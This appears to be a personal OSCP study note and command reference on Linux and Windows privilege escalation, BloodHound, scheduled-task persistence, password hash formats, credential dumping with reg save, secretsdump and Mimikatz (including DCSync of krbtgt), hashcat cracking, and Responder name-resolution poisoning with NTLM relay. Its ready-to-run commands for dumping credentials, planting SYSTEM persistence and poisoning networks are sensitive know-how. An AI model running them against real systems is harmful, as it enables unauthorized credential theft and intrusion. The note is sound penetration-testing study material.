---
title: Privilege escalation, persistence, and password attacks
description: 1. Privilege escalation overview 2. Linux privilege escalation 3. Windows
  privilege escalation 4. BloodHound (attack-path mapping) 5. Persistence 6. Password
  attacks — concepts 7. Password representations / hash….
tags:
  - oscp
  - academy
  - privilege-escalation
  - persistence
  - password-attacks
  - credentials
  - reference
type: academy-note
references:
  - '[[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation]]'
  - '[[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation]]'
  - '[[OSCP/06-Active-Directory/01-AD-Enumeration]]'
  - '[[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning]]'
  - '[[OSCP/03-Initial-Access/Credential-Attacks]]'
  - '[[OSCP/Reference/Persistence]]'
  - '[[OSCP/Reference/Credentials]]'
---

# Privilege escalation, persistence, and password attacks

> Study notes (my own words) + CLI breakdowns. Flow: turn a low-priv foothold into admin/SYSTEM, keep access, then harvest and crack credentials. All in-scope/authorized per RoE.

> [!note] Related vault notes
> - Linux privesc technique: [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation]] · checklist: [[OSCP/04-Linux-Escalation/Linux-Privesc-Checklist]] · commands: [[OSCP/Reference/Linux]]
> - Windows privesc technique: [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation]] · commands: [[OSCP/Reference/Windows]]
> - BloodHound / AD: [[OSCP/06-Active-Directory/01-AD-Enumeration]] · [[OSCP/Reference/AD-Tools]]
> - Persistence: [[OSCP/Reference/Persistence]]
> - Password / credential attacks: [[OSCP/03-Initial-Access/Credential-Attacks]] · [[OSCP/Reference/Credentials]]
> - Responder / name poisoning: [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning]]

---

## Topics

1. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#1. Privilege escalation overview|Privilege escalation overview]]
2. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#2. Linux privilege escalation|Linux privilege escalation]]
3. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#3. Windows privilege escalation|Windows privilege escalation]]
4. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#4. BloodHound — attack-path mapping|BloodHound (attack-path mapping)]]
5. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#5. Persistence|Persistence]]
6. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#6. Password attacks — concepts|Password attacks — concepts]]
7. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#7. Password representations / hash formats|Password representations / hash formats]]
8. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#8. Obtaining hashes|Obtaining hashes (SAM, NTDS, Mimikatz, secretsdump)]]
9. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#9. Hashcat|Hashcat]]
10. [[OSCP/Reference/Privesc-Persistence-and-Password-Attacks#10. Credential sniffing & Responder|Credential sniffing & Responder]]

---

## 1. Privilege escalation overview

You usually land as a **low-priv** user. Goal: reach **root** (Linux) or **Administrator/SYSTEM** (Windows). Techniques are OS-specific and mostly target **misconfiguration** rather than memory-corruption exploits.

---

## 2. Linux privilege escalation

### SUID / SGID hunting

Files with the SUID bit run **as the file owner** (often root). A writable or abusable SUID-root binary = root.

```bash
find / -perm -4000 2>/dev/null          # SUID files
find / -perm -2000 2>/dev/null          # SGID files
find / -perm -6000 2>/dev/null          # SUID+SGID
find / -perm -4000 -o -perm -2000 2>/dev/null   # either
```

- `-perm -4000` = SUID bit set; `-2000` = SGID; `-6000` = both. `2>/dev/null` hides permission-denied noise. Cross-check hits against **GTFOBins** for known abuse.

### Other Linux privesc checks

- `sudo -l` — what you can run via sudo (NOPASSWD / wildcard entries → escalation).
- Writable cron jobs / `crontab -l`, `/etc/cron.*` scripts you can edit.
- `getcap -r / 2>/dev/null` — file capabilities (e.g. `cap_setuid`).
- World-writable files in root-owned paths; writable `PATH` dirs; kernel exploits (Linux Exploit Suggester).
- **Automation:** **LinPEAS** / linux-exploit-suggester enumerate all of the above fast.

---

## 3. Windows privilege escalation

Common misconfig targets:
- **Unquoted service paths** — a service path with spaces and no quotes (`C:\Program Files\...`) lets you drop a binary earlier in the path that runs as the service account.
- **Weak service permissions** — you can change a service's binary (`sc config`) → runs as SYSTEM on restart. Check ACLs with `icacls`.
- **`AlwaysInstallElevated`** registry key — MSI packages install as SYSTEM for any user (check HKLM **and** HKCU).
- **Writable autoruns / scheduled tasks**, stored creds, token abuse.

### Tooling

- **PowerUp** (part of PowerSploit / Empire, by harmj0y) — pure PowerShell; finds user-modifiable services, unquoted paths, AlwaysInstallElevated, etc., and tells you how to abuse each:

  ```powershell
  Import-Module .\PowerUp.ps1
  Invoke-AllChecks
  ```

- **SharpUp** — C# port of PowerUp (GhostPack).
- **WinPEAS** — broad Windows privesc enumeration.
- **Meterpreter** `getsystem` / local-exploit post modules.
- Manual ACL check: `icacls "C:\Path\service.exe"`.

---

## 4. BloodHound — attack-path mapping

Graphs Active Directory relationships (sessions, group memberships, ACLs) to reveal the shortest path from "owned" to **Domain Admin**. Defenders should run it too.

- **Ingestor = SharpHound** (C#/PowerShell) collects the data; BloodHound (the GUI) visualizes it.
- Prebuilt queries include **"Find Principals with DCSync Rights"**, "Shortest Path to Domain Admins", "Kerberoastable users," etc.

```powershell
# SharpHound collection (run on a domain-joined host as a domain user)
.\SharpHound.exe -c All
# or PowerShell collector
Invoke-BloodHound -CollectionMethod All
```

- `-c All` / `-CollectionMethod All` = gather sessions, local admin, trusts, ACLs, etc. Load the resulting `.json`/zip into the BloodHound GUI.

---

## 5. Persistence

Keep access across reboots / dead implants. Document everything you add and **remove it at the end**.

### Scheduled tasks (`schtasks`)

```cmd
schtasks /create /tn [taskname] /s [targetIP] /u [user] /p [password] /tr [command] /sc onstart
schtasks /create ... /ru SYSTEM        :: run as SYSTEM instead of a user
schtasks /query /s [targetIP]          :: verify it's scheduled
```

- `/create` make task, `/tn` task name, `/s` remote system, `/u` `/p` creds, `/tr` command to run, `/sc` schedule, `/ru SYSTEM` run-as account, `/query` list tasks.
- Linux equivalents: cron entries, systemd units/timers, `.bashrc`/profile hooks, SSH `authorized_keys`.

---

## 6. Password attacks — concepts

Weak/reused passwords are often the fastest path. Three families:
- **Password guessing** (online, against a live service) — Hydra, lockout-aware.
- **Password cracking** (offline, against captured hashes) — Hashcat/John.
- **Credential sniffing / coercion** (get the system to hand you a hash) — Responder.

`pw-inspector` to shape dictionaries to a policy:

```bash
pw-inspector -m 8 -c 3 -lunps -i wordlist.txt | sort -u > dictionary.txt
```

- `-m 8` min length 8, `-c 3` require 3 charset classes, `-lunps` = lower/upper/num/print/special sets to consider.

---

## 7. Password representations / hash formats

### Windows

- **Local accounts** → **SAM** database. Older Windows stored **LANMAN (LM)** + **NT** hashes.
- **Active Directory** → `%systemroot%\ntds\ntds.dit` on every domain controller.
- **LM hash** — notoriously weak (uppercases, splits into two 7-char halves, no salt) → trivially cracked. Disabled by default on modern Windows.
- **NT hash** — straight **MD4** of the password (up to 127 chars), **unsalted** → identical passwords = identical hashes (enables pass-the-hash & fast cracking).

### Windows network auth (challenge/response)

- **LM / NTLMv1 Challenge-Response** — server sends a challenge; client responds using the LM/NT hash. Weak, crackable.
- **NTLMv2** — stronger response built on the NT hash + client/server challenges + timestamp. This is what **Responder** typically captures (**NetNTLMv2**) — you crack it offline (you don't get the NT hash directly, you get a crackable response).
- Hashes may sit in **LSASS** memory for logged-on users (where Mimikatz reads them).

### Linux/UNIX

- `crypt(3)`-based reps in `/etc/shadow`. Modern distros use salted schemes: **MD5-crypt** (`$1$`), **SHA-256** (`$5$`), **SHA-512** (`$6$`), bcrypt (`$2y$`). Salts mean identical passwords ≠ identical hashes.

---

## 8. Obtaining hashes

- **SAM dump** — read SAM + SYSTEM hives (Mimikatz, `reg save`, or MSF `hashdump`):

  ```cmd
  reg save HKLM\SAM sam.save
  reg save HKLM\SYSTEM system.save
  ```

- **AD / NTDS** — grab `ntds.dit` + SYSTEM hive (e.g., VSS copy), then extract offline.
- **Impacket `secretsdump.py`** — pull hashes from a live host or from SAM/SYSTEM/NTDS files:

  ```bash
  secretsdump.py DOMAIN/user:password@targetIP            # remote, over the network
  secretsdump.py -sam sam.save -system system.save LOCAL  # from saved hives
  secretsdump.py -ntds ntds.dit -system system.save LOCAL # from NTDS
  ```

- **DCSync** — ask a DC to replicate password data over MS-DRSR (needs replication rights; Mimikatz `lsadump::dcsync`). No code on the DC needed.

  ```text
  mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt
  ```

- **Mimikatz** — dump credentials/hashes from **LSASS** memory (sometimes cleartext):

  ```text
  mimikatz # privilege::debug
  mimikatz # sekurlsa::logonpasswords
  ```

- **MSF psexec** — authenticate with creds/hash, drop Meterpreter, `hashdump`.

---

## 9. hashcat

Free GPU cracker (hashcat.net). Hash-mode numbers (`-m`) and attack modes (`-a`) are the two things to memorize.

```bash
hashcat --help                       # list every -m hash mode and -a attack mode
```

### Attack modes (`-a`)

| `-a` | Attack                               |
|------|--------------------------------------|
| `0`  | Straight (dictionary/wordlist)       |
| `1`  | Combinator (two wordlists joined)    |
| `3`  | Brute-force / **mask**               |
| `6`  | Hybrid wordlist + mask (**append**)  |
| `7`  | Hybrid mask + wordlist (**prepend**) |

### Common hash modes (`-m`)

| `-m`   | Hash                               |
|--------|------------------------------------|
| `0`    | MD5                                |
| `100`  | SHA1                               |
| `1000` | NTLM (NT hash)                     |
| `1800` | sha512crypt `$6$` (Linux)          |
| `3000` | LM                                 |
| `5500` | NetNTLMv1                          |
| `5600` | **NetNTLMv2** (Responder captures) |

### Masks & charsets (`-a 3` / hybrid)

- Built-ins: `?l` lower, `?u` upper, `?d` digit, `?s` special, `?a` all, `?b` raw byte.
- Append 4 digits: `-a 6 ?d?d?d?d`
- Prepend 4 digits: `-a 7 ?d?d?d?d`
- Append 2 digits + special: `-a 6 ?d?d?s`

### Running it

```bash
hashcat -w 3 -a 0 -m 5600 NTLMv2.txt /opt/password.lst       # dict attack on NetNTLMv2
hashcat -m 5600 hash.txt password_list.txt -o cracked.txt    # write results to file
hashcat -m 3000 --show sam.txt                               # show already-cracked LM
cat hashcat.potfile                                          # cleartext of cracked hashes (sensitive!)
```

**Flag breakdown:**
- `-m` hash type, `-a` attack mode, `-w 3` workload (perf), `-o file` output, `--show` display already-cracked, `-r rules/<file>` apply a rules file (mangling).
- **`hashcat.potfile`** stores cracked hash→cleartext; Hashcat skips hashes already in it (sensitive — treat as creds). Rules live in `/usr/local/share/doc/hashcat/rules/`.

> Labs 3.3 / 3.5: Hashcat.

---

## 10. Credential sniffing & Responder

Instead of cracking, make a victim **authenticate to you**, then capture its NetNTLMv2.

**Responder** (Laurent Gaffié) poisons broadcast/multicast name resolution:
- Abuses **LLMNR**, **NBT-NS**, and **mDNS** — when a host mistypes/fails DNS, it broadcasts "who is WINDOWS01?"; Responder answers with the attacker's IP, the victim connects and authenticates, and Responder grabs the **NetNTLMv2** challenge/response.
- **WPAD** abuse — answer the `wpad` lookup so hosts use you as their web proxy (MITM), optionally forcing NTLM auth.

```bash
sudo responder -I eth0 -wv
```

- `-I eth0` = listening interface, `-w` = start the WPAD rogue proxy, `-v` = verbose. Captured hashes land in `/usr/share/responder/logs/` → feed to Hashcat `-m 5600`.

### Chaining: Responder + SMB relay

If signing isn't enforced, don't crack — **relay** the captured auth straight to another host:
1. Responder poisons name resolution → victim authenticates.
2. Relay that authentication (e.g., `ntlmrelayx.py`) to a target that accepts it → code exec / hashes there.

### Wildcard-DNS extension (beyond the broadcast domain)

Broadcast poisoning only reaches the local segment. An authenticated user can add a **wildcard DNS record** so lookups enterprise-wide resolve to the Responder host:

```powershell
# Powermad (adds ADIDNS wildcard node)
Enable-ADIDNSNode -Node * -Data $ResponderIP
```

```bash
# Impacket-style DNS update
./DNSUpdate.py -DNS $DNS_IP -u $USER -p $PASS -a ad -r '*' -d $ResponderIP   # add wildcard
./DNSUpdate.py -DNS $DNS_IP -u $USER -p $PASS -a rm -r '*'                   # remove it (cleanup!)
```

- `-a ad|rm` = add/remove, `-r '*'` = the wildcard record, `-d` = data (your IP). **A wildcard DNS record persists** — remove it when done.

### Defenses (for the report)

- Disable **LLMNR / NBT-NS / mDNS**; configure WPAD properly (or a real `wpad` DNS entry); enforce **SMB signing**; segment broadcast domains; restrict who can write ADIDNS records.

---

## Quick command cheat-sheet

```bash
# Linux privesc
find / -perm -4000 2>/dev/null ; sudo -l ; getcap -r / 2>/dev/null

# Windows privesc
Import-Module .\PowerUp.ps1 ; Invoke-AllChecks      # or SharpUp.exe / winpeas.exe
icacls "C:\Path\service.exe"

# BloodHound
.\SharpHound.exe -c All           # then load into BloodHound GUI

# Persistence
schtasks /create /tn upd /tr cmd.exe /sc onstart /ru SYSTEM ; schtasks /query

# Get hashes
reg save HKLM\SAM sam.save ; reg save HKLM\SYSTEM system.save
secretsdump.py -sam sam.save -system system.save LOCAL
mimikatz: privilege::debug ; sekurlsa::logonpasswords ; lsadump::dcsync /user:krbtgt

# Crack
hashcat -m 1000 -a 0 nt.txt rockyou.txt -r rules/best64.rule     # NTLM dict+rules
hashcat -m 5600 -a 0 ntlmv2.txt /opt/password.lst -o cracked.txt # NetNTLMv2

# Coerce
sudo responder -I eth0 -wv        # then crack -m 5600, or relay with ntlmrelayx.py
```

**Quick reference:** Hashcat `-m 1000` NTLM, `-m 3000` LM, `-m 5600` NetNTLMv2, `-m 1800` sha512crypt; `-a 0/3/6/7`; `find -perm -4000` (SUID); Responder poisons **LLMNR/NBT-NS/mDNS**; **SMB signing** defeats relay.
